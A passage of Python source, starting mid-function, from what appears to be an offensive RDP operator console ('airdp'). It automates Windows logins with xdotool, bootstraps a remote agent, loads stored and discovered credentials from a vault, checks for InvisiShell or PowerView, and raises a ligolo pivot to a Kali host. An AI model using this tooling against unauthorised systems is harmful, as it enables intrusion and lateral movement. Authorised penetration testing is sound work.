                            self.win_login = prof.get("win_login") or self.win_login
                        try:
                            saved = _saved_creds(newt, prompt=False)
                        except Exception:
                            saved = None
                        if saved:
                            if saved.get("rdp_password"):
                                self.rdp_password = saved["rdp_password"]
                            if saved.get("win_login"):
                                self.win_login = saved["win_login"]
                            if saved.get("win_password") is not None:
                                self.win_pass = saved["win_password"]
                        self.win_domain, self.win_user = _split_login(self.win_login)
                        self.local_env.update({
                            "AIRDP_WIN_USER": self.win_user,
                            "AIRDP_WIN_DOMAIN": self.win_domain,
                            "AIRDP_WIN_LOGIN": self.win_login,
                            "WINUSER": self.win_user,
                            "WINDOMAIN": self.win_domain,
                        })
                        clipmod.start_sync(newt)
                        print(f"[*] cible active : {newt} (ancienne session conservée : {oldt})")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "opsec":
                self._remote(
                    "try { $m = [System.Diagnostics.Process]::GetCurrentProcess().Modules | Where-Object { $_.ModuleName -like '*InShell*' -or $_.ModuleName -like '*InvisiShell*' } | ForEach-Object { $_.ModuleName }; "
                    "if ($m) { Write-Output ('INVISI: profiler ' + ($m -join ',')) } "
                    "elseif (Get-Command Get-DomainUser -ErrorAction SilentlyContinue) { Write-Output 'INVISI: actif (modules PowerShell chargés en mémoire)' } "
                    "else { Write-Output 'INVISI: absent' } } catch { Write-Output ('INVISI: error ' + $_.Exception.Message) }"
                )
                try:
                    from . import security
                    from .util import get_config

                    stg = get_config("win_stage", "%TEMP%\\airdp")
                    print(f"[*] staging Windows configuré : {stg}")
                    rows = security.verify_all_tools()
                    bad = [r for r in rows if not r.get("ok")]
                    print(f"[*] manifeste outils: {len(rows)} fichiers, {len(bad)} invalide(s)")
                    xdir = session_dir(self.target) / "share" / "xfer"
                    n = len([p for p in xdir.iterdir() if p.is_file()]) if xdir.is_dir() else 0
                    print(f"[*] fichiers xfer résiduels: {n}")
                except Exception:
                    pass
                continue
            if head == "config":
                try:
                    from .util import read_config, set_config

                    toks = shlex.split(rest)
                    if len(toks) >= 3 and toks[0].lower() == "set":
                        set_config(toks[1], " ".join(toks[2:]))
                        print(f"[+] config {toks[1]} = {' '.join(toks[2:])}")
                    else:
                        for k, v in read_config().items():
                            print(f"{k} = {v}")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head in ("script", "run"):
                try:
                    from . import automation

                    toks = _safe_split(rest)
                    if not toks:
                        print("usage: script <fichier> [--resume] [--json]")
                        continue
                    path = os.path.expanduser(toks[0])
                    as_json = "--json" in toks
                    res = automation.run_script(
                        target=self.target,
                        script_path=path,
                        resume=("--resume" in toks),
                        as_json=as_json,
                        out=(lambda s: (sys.stdout.write(s), sys.stdout.flush())),
                        creds=(self.win_user, self.win_pass, self.win_domain),
                    )
                    if as_json:
                        import json as _json

                        print(_json.dumps(redact.redact_obj(res), ensure_ascii=False, default=str))
                    elif not res.get("ok"):
                        print(f"[!] script échoué: {res.get('error')}", file=sys.stderr)
                    else:
                        print(f"[+] script terminé ({res.get('steps')} étapes)")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "bundle":
                try:
                    from .diagnostics import build_debug_bundle

                    p = build_debug_bundle(self.target)
                    print(f"[+] bundle: {p}")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "metrics":
                toks = _safe_split(rest)
                if toks and toks[0].lower() == "reset":
                    metrics.reset()
                    print("[+] métriques réinitialisées")
                else:
                    for line in metrics.summary_lines():
                        print(line)
                continue
            if head == "doctor" and "deep" in rest.lower():
                try:
                    from .diagnostics import doctor_deep, print_doctor_report

                    rep = doctor_deep(self.target)
                    print_doctor_report(rep, as_json=("--json" in rest.lower()))
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "vault":
                try:
                    from . import vault as vaultmod

                    toks = _safe_split(rest)
                    sub = toks[0].lower() if toks else "status"
                    if sub == "lock":
                        vaultmod.lock_vault()
                        print("[+] coffre verrouillé")
                    elif sub == "unlock":
                        vaultmod.vault_discovered()
                        print("[+] coffre déverrouillé")
                    else:
                        print(f"vault: cache={'oui' if vaultmod._KEY_CACHE.get('password') else 'non'}")
                except Exception as e:
                    print(f"[!] {e}", file=sys.stderr)
                continue
            if head == "down":
                _cleanup_target_session(self.target)
                print(f"[+] session arrêtée et connexion RDP fermée: {self.target}")
                break
            self._remote(stripped)


def _xdo(display, args, stdin_text=None):
    try:
        return subprocess.run(
            ["xdotool"] + args,
            env={**os.environ, "DISPLAY": display},
            input=stdin_text,
            capture_output=True,
            text=True,
            timeout=8,
        )
    except Exception:
        return None


def _dismiss_popups(target):
    s = rdp.get_session(target)
    disp = s.get("display") if s else None
    if not disp:
        return
    rdp_pid = s.get("pid")
    if not rdp_pid:
        return
    rdp_wid = rdp.find_window(disp, rdp_pid, timeout=1, headless=not s.get("gui"))
    r = _xdo(disp, ["search", "--onlyvisible", "--pid", str(rdp_pid), "--name", ".*"])
    all_wids = (r.stdout.strip().splitlines() if r and r.stdout else [])
    all_wids = [w.strip() for w in all_wids if w.strip()]
    popup_wids = [w for w in all_wids if w != rdp_wid]
    if not popup_wids:
        if rdp_wid:
            _xdo(disp, ["windowfocus", "--sync", rdp_wid])
            _xdo(disp, ["key", "Escape"])
            time.sleep(0.2)
        return
    for wid in popup_wids:
        # Ne jamais envoyer Alt+F4 à une fenêtre xfreerdp : risque de fermer la session RDP.
        _xdo(disp, ["windowfocus", "--sync", wid])
        time.sleep(0.1)
        _xdo(disp, ["key", "--clearmodifiers", "Escape"])
        time.sleep(0.2)
    if rdp_wid:
        _xdo(disp, ["windowfocus", "--sync", rdp_wid])


def _windows_login_attempt(target, rdp_login, win_login, win_pass, dismiss=False):
    s = rdp.get_session(target)
    disp = s.get("display")
    pid = s.get("pid")
    if not disp:
        return False
    w = int(s.get("width") or 1280)
    h = int(s.get("height") or 800)
    if dismiss:
        _xdo(disp, ["key", "Return"])
        time.sleep(1.5)
    wid = rdp.find_window(disp, pid, timeout=3, headless=not s.get("gui"))
    if wid:
        _xdo(disp, ["windowfocus", "--sync", wid])
    same = (win_login or "").strip().lower() == (rdp_login or "").strip().lower()
    if not same and win_login:
        _xdo(disp, ["mousemove", "--sync", str(w // 2), str(int(h * 0.57))])
        _xdo(disp, ["click", "1"])
        time.sleep(0.3)
        _xdo(disp, ["key", "--clearmodifiers", "ctrl+a"])
        time.sleep(0.1)
        _xdo(disp, ["type", "--clearmodifiers", "--delay", "25", win_login])
        time.sleep(0.2)
    _xdo(disp, ["mousemove", "--sync", str(w // 2), str(int(h * 0.6375))])
    _xdo(disp, ["click", "1"])
    time.sleep(0.4)
    _xdo(disp, ["key", "--clearmodifiers", "ctrl+a"])
    time.sleep(0.1)
    _xdo(disp, ["type", "--clearmodifiers", "--delay", "25", "--file", "-"], stdin_text=win_pass or "")
    time.sleep(0.2)
    _xdo(disp, ["key", "Return"])
    time.sleep(1.0)
    return True


def setup_all(target, rdp_password, rdp_login, win_login, win_pass):
    print(f"\n[*] Connexion RDP vers {target} ...")
    try:
        session, new = rdp.start_session(target, rdp_password)
        print(
            f"[+] RDP {'démarrée' if new else 'déjà active'} "
            f"(display={session.get('display')}, pid={session.get('pid')})"
        )
    except Exception as e:
        print(f"[!] RDP: {e}", file=sys.stderr)
        print("[i] Corrigez puis tapez 'setup' dans la console pour réessayer.", file=sys.stderr)
        return False
    try:
        from .vault import save_profile

        wd, wu = _split_login(win_login)
        save_profile(target, rdp_login, win_login, wd, wu)
    except Exception:
        pass
    print("[*] Attente de la session Windows ...")
    time.sleep(5.0)
    if not rdp.is_up(target):
        print("[!] La session a été fermée juste après la connexion (xfreerdp arrêté / déconnexion Windows).", file=sys.stderr)
        try:
            from .util import tail

            logtxt = tail(rdp.session_dir(target) / "logs" / "xfreerdp.log", 20)
            if logtxt:
                print(logtxt, file=sys.stderr)
        except Exception:
            pass
        return False
    _dismiss_popups(target)
    try:
        ok, msg = rdp.bootstrap_agent(target, timeout=30.0)
    except Exception as e:
        ok, msg = False, str(e)
    if not ok:
        print("[*] Agent non détecté ; tentative de connexion sur l'écran Windows ...")
        _dismiss_popups(target)
        _windows_login_attempt(target, rdp_login, win_login, win_pass)
        time.sleep(8.0)
        _dismiss_popups(target)
        try:
            ok, msg = rdp.bootstrap_agent(target, timeout=15.0)
        except Exception as e:
            ok, msg = False, str(e)
    if not ok:
        print("[*] Nouvelle tentative après fermeture d'un éventuel message Windows ...")
        _dismiss_popups(target)
        _windows_login_attempt(target, rdp_login, win_login, win_pass, dismiss=True)
        time.sleep(8.0)
        _dismiss_popups(target)
        try:
            ok, msg = rdp.bootstrap_agent(target, timeout=20.0)
        except Exception as e:
            ok, msg = False, str(e)
    print("[*] Démarrage de l'agent Windows (partage \\\\tsclient\\airdp) ...")
    print(("[+] " if ok else "[!] ") + msg)
    if not ok:
        shot = rdp.capture_screen(target)
        if shot:
            print(f"[i] Capture de l'écran RDP enregistrée : {shot}", file=sys.stderr)
        print("[i] Vérifiez la capture : écran de connexion Windows, erreur de domaine/trust, ou identifiants Windows différents (relancez 'setup').", file=sys.stderr)
        print("[i] Si la capture affiche 'The trust relationship ... failed', réparez le canal sécurisé AD de la machine ou utilisez un compte local admin dans l'identifiant Windows.", file=sys.stderr)
    client = AgentClient(target)
    if client.alive():
        try:
            rdp.clean_edge_via_agent(client)
        except Exception:
            pass
        try:
            pong = client.ping()
            if pong.get("cwd"):
                print(f"[*] Shell Windows prêt (cwd={pong['cwd']})")
        except Exception:
            pass
        pid = clipmod.start_sync(target)
        print(f"[*] Synchro clipboard active (pid={pid})")
    else:
        print("[i] Tapez 'bootstrap' dans la console si l'agent n'est pas encore prêt.", file=sys.stderr)
    print("[*] Pivot ligolo ...")
    try:
        st = pivotmod.pivot_up(target, interface="airdp", mode="auto")
        print(f"[+] Pivot prêt: interface={st.get('interface')} mode={st.get('mode')} via {st.get('kali_ip')}:{st.get('port')}")
    except Exception as e:
        print(f"[!] Pivot: {e}", file=sys.stderr)
        print("[i] Relancez dans la console : pivot up --mode rdp|bind|reverse", file=sys.stderr)
    return True


def _print_banner():
    from airdp import print_banner

    print_banner()


def _try_vault_creds(target, prompt=False):
    try:
        from . import vault as vaultmod
    except Exception:
        return None
    try:
        if not vaultmod.VAULT.exists():
            return None
    except Exception:
        return None
    password = None
    if os.environ.get("AIRDP_VAULT_PASSWORD"):
        password = os.environ["AIRDP_VAULT_PASSWORD"]
    elif vaultmod._KEY_CACHE.get("password"):
        password = vaultmod._KEY_CACHE.get("password")
    elif prompt and sys.stdin.isatty():
        try:
            password = getpass.getpass("Mot de passe maître du coffre (Entrée pour ignorer) : ").strip()
        except (EOFError, KeyboardInterrupt):
            return None
        if not password:
            return None
    else:
        return None
    try:
        return vaultmod.vault_get(target, password=password)
    except Exception as e:
        print(f"[!] coffre: {e}", file=sys.stderr)
        return None


def _saved_creds(target, prompt=False):
    out = {}
    try:
        v = _try_vault_creds(target, prompt=prompt)
        if isinstance(v, dict):
            out.update(v)
    except Exception:
        pass
    try:
        from . import credstore

        c = credstore.load_creds(target)
        if isinstance(c, dict):
            out.update({k: v for k, v in c.items() if v is not None})
    except Exception:
        pass
    return out or None


def run_interactive():
    try:
        security.load_protected_secrets()
        redact.register_env_secrets()
    except Exception:
        pass
    _print_banner()
    targets = _saved_targets()
    if targets:
        print("\nSessions RDP enregistrées :")
        for i, t in enumerate(targets, 1):
            print(f"  [{i}] {t:<38} {_session_line(t)}")
        print("  [n] nouvelle session / saisir un hôte ou user@host")
    try:
        raw = _ask("Numéro de session RDP (ou hôte/IP, 'n' pour nouvelle)", default="")
        host = ""
        port = 3389
        default_user = ""
        selected = None
        if targets and raw.isdigit() and 1 <= int(raw) <= len(targets):
            selected = targets[int(raw) - 1]
            info = parse_target(selected)
            host, port = info["host"], info["port"]
            default_user = f"{info['domain']}\\{info['user']}" if info.get("domain") else info["user"]
        elif raw.lower() in ("n", "new", "") and not (raw == "" and targets):
            raw2 = _ask("Hôte/IP Windows (ou user@host)")
            if "@" in raw2:
                selected = raw2
                info = parse_target(selected)
                host, port = info["host"], info["port"]
                default_user = f"{info['domain']}\\{info['user']}" if info.get("domain") else info["user"]
            else:
                host = raw2
        elif raw == "" and targets:
            selected = targets[0]
            info = parse_target(selected)
            host, port = info["host"], info["port"]
            default_user = f"{info['domain']}\\{info['user']}" if info.get("domain") else info["user"]
        else:
            if "@" in raw:
                selected = raw
                info = parse_target(selected)
                host, port = info["host"], info["port"]
                default_user = f"{info['domain']}\\{info['user']}" if info.get("domain") else info["user"]
            else:
                host = raw
        if not host:
            print("[-] hôte manquant", file=sys.stderr)
            return 1
        profile = {}
        try:
            from .vault import load_profiles

            if selected:
                profile = load_profiles().get(selected, {}) or {}
        except Exception:
            profile = {}

        # Reprise immédiate d'une session RDP déjà active : aucun mot de passe RDP à ressaisir.
        if selected and rdp.is_up(selected):
            agent_up = AgentClient(selected).alive(max_age=10.0)
            if not agent_up:
                print("[*] Session RDP active mais agent non connecté — tentative de démarrage de l'agent...")
                try:
                    ok_boot, msg_boot = rdp.bootstrap_agent(selected, timeout=20.0, force=False)
                    print(("[+] " if ok_boot else "[!] ") + msg_boot)
                except Exception as e:
                    print(f"[!] bootstrap agent: {e}", file=sys.stderr)
                agent_up = AgentClient(selected).alive(max_age=10.0)
            saved = _saved_creds(selected, prompt=False)
            if saved:
                rdp_login = saved.get("rdp_login") or profile.get("rdp_login") or default_user
                win_login = saved.get("win_login") or profile.get("win_login") or rdp_login
                rdp_password = saved.get("rdp_password") or ""
                win_pass = saved.get("win_password") if saved.get("win_password") is not None else rdp_password
            else:
                rdp_login = profile.get("rdp_login") or default_user or selected
                win_login = profile.get("win_login") or rdp_login
                rdp_password = ""
                win_pass = ""
                try:
                    from . import vault as vaultmod

                    if vaultmod.VAULT.exists():
                        print("[i] Coffre verrouillé : tapez 'unlock' dans la console pour charger les creds découverts.", file=sys.stderr)
                except Exception:
                    pass
            win_domain, win_user = _split_login(win_login)
            target = selected
            print(f"\n[+] Session RDP active ({'agent joignable' if agent_up else 'agent non joignable'}) : reprise de {target}")
            if agent_up:
                try:
                    clipmod.start_sync(target)
                except Exception:
                    pass
            console = AirDPConsole(target, rdp_password, rdp_login, win_login, win_domain, win_user, win_pass)
            console.run()
            return 0

        if selected and not rdp.is_up(selected):
            print(f"[*] Aucune session RDP active pour {selected} — reconnexion nécessaire.", file=sys.stderr)
        saved = _saved_creds(selected, prompt=False) if selected else None
        rdp_login = ""
        rdp_password = None
        win_login = profile.get("win_login") or ""
        win_pass = None
        if saved:
            rdp_login = saved.get("rdp_login") or profile.get("rdp_login") or default_user or ""
            if saved.get("rdp_password"):
                rdp_password = saved.get("rdp_password")
            win_login = saved.get("win_login") or win_login or rdp_login
            if saved.get("win_password") is not None:
                win_pass = saved.get("win_password")
            if rdp_password:
                print(f"[+] Identifiants enregistrés chargés pour {selected}")
        if profile.get("rdp_login") and not rdp_login:
            rdp_login = profile["rdp_login"]
        if not rdp_login:
            rdp_login = default_user or ""
        if not rdp_login:
            rdp_login = _ask("Identifiant RDP (DOMAINE\\user)", default=default_user or None)
        if not rdp_login:
            print("[-] identifiant RDP manquant", file=sys.stderr)
            return 1
        base_target = f"{rdp_login}@{host}"
        target = base_target + (f":{port}" if port != 3389 else "")
        if selected and rdp_login == default_user and "@" in selected:
            target = selected
        parse_target(target)
        if rdp_password is None:
            env_pw = os.environ.get("AIRDP_PASSWORD")
            rdp_password = env_pw if env_pw else _ask_secret("Mot de passe RDP")
        if not win_login:
            win_login = _ask("Identifiant Windows (DOMAINE\\user)", default=profile.get("win_login") or rdp_login)
        if win_pass is None:
            env_wp = os.environ.get("AIRDP_WIN_PASS")
            if env_wp:
                win_pass = env_wp
            elif (win_login or "").strip().lower() == (rdp_login or "").strip().lower():
                win_pass = rdp_password
            else:
                win_pass = _ask_secret("Mot de passe Windows", default=rdp_password)
        win_domain, win_user = _split_login(win_login)
    except EOFError:
        return 1
    except KeyboardInterrupt:
        print("\n^C")
        try:
            sel = selected
        except Exception:
            sel = None
        if sel:
            _cleanup_target_session(sel)
            print(f"[+] Session arrêtée et connexion RDP fermée : {sel}")
        return 130

    print(f"\n[*] Cible: {target}")
    setup_all(target, rdp_password, rdp_login, win_login, win_pass)
    try:
        no_save = os.environ.get("AIRDP_NO_SAVE_RDP", "").strip().lower() in ("1", "true", "yes", "on")
        if not no_save and rdp.is_up(target) and rdp_password is not None:
            from . import credstore

            credstore.save_creds(
                target,
                {
                    "rdp_login": rdp_login,
                    "rdp_password": rdp_password,
                    "win_login": win_login,
                    "win_password": win_pass,
                },
            )
            print(f"[+] Identifiants RDP mémorisés (chiffrés localement) pour {target}")
    except Exception as e:
        print(f"[!] mémorisation identifiants: {e}", file=sys.stderr)
    console = AirDPConsole(target, rdp_password, rdp_login, win_login, win_domain, win_user, win_pass)
    try:
        console.run()
    except KeyboardInterrupt:
        print("\n^C")
        _cleanup_target_session(target)
        print(f"[+] Session arrêtée et connexion RDP fermée : {target}")
    return 0
